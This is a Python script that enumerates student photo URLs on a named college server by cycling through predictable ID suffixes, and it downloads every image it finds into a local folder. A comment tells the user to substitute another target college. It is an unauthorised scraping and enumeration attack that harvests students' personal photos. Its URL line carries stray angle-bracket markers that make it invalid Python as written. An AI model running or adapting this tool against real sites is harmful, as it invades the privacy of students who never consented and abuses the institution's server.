import os
import time
import string
import requests

# --------------------------------------------------
# Configuration
# --------------------------------------------------

BASE_URL = <<"http://103.159.33.78/qiscet/StudentPhotos/<<23491A66>>{}.jpg">>  #here you need to addthe target college website by default it is Qiscet collage.

OUTPUT_FOLDER = "Qis_VLSI"  #Folder name 

# Delay between requests
DELAY = 0.2

# Stop after this many consecutive failures
MAX_FAILURES = 3

# --------------------------------------------------
# Create output directory
# --------------------------------------------------

os.makedirs(OUTPUT_FOLDER, exist_ok=True)

session = requests.Session()

# --------------------------------------------------
# Generate suffixes
#
# 01 ... 99
# a1 ... a9
# b1 ... b9
# ...
# z1 ... z9
# --------------------------------------------------

suffixes = []

# Numeric: 01 -> 99
for i in range(1, 100):
    suffixes.append(f"{i:02d}")

# Alphabetic: a1 -> z9
for letter in string.ascii_lowercase:
    for number in range(1, 10):
        suffixes.append(f"{letter}{number}")

# --------------------------------------------------
# Download
# --------------------------------------------------

failures = 0
downloaded = 0

for suffix in suffixes:

    filename = f"23491a66{suffix}.jpg"   #The files will save with the name
    url = BASE_URL.format(suffix)
    filepath = os.path.join(OUTPUT_FOLDER, filename)

    print(f"[*] Checking {filename}")

    try:
        response = session.get(
            url,
            timeout=10,
            allow_redirects=True
        )

        content_type = response.headers.get(
            "Content-Type", ""
        ).lower()

        # ------------------------------------------
        # Valid image
        # ------------------------------------------

        if response.status_code == 200 and content_type.startswith("image/"):

            with open(filepath, "wb") as f:
                f.write(response.content)

            downloaded += 1
            failures = 0

            print(f"[+] Downloaded: {filename}")

        # ------------------------------------------
        # 404 / invalid response
        # ------------------------------------------

        else:

            failures += 1

            print(
                f"[-] Failed: {filename} "
                f"(HTTP {response.status_code}) "
                f"Failure {failures}/{MAX_FAILURES}"
            )

        # ------------------------------------------
        # Stop after 3 consecutive failures
        # ------------------------------------------

        if failures >= MAX_FAILURES:

            print()
            print(
                f"[!] {MAX_FAILURES} consecutive failures."
            )
            print("[!] Stopping enumeration.")
            break

    except requests.RequestException as error:

        failures += 1

        print(
            f"[!] Request error: {error} "
            f"Failure {failures}/{MAX_FAILURES}"
        )

        if failures >= MAX_FAILURES:

            print()
            print(
                f"[!] {MAX_FAILURES} consecutive failures."
            )
            print("[!] Stopping enumeration.")
            break

    time.sleep(DELAY)

# --------------------------------------------------
# Summary
# --------------------------------------------------

print()
print("=" * 50)
print(f"Downloaded images : {downloaded}")
print(f"Output directory  : {OUTPUT_FOLDER}")
print("=" * 50)
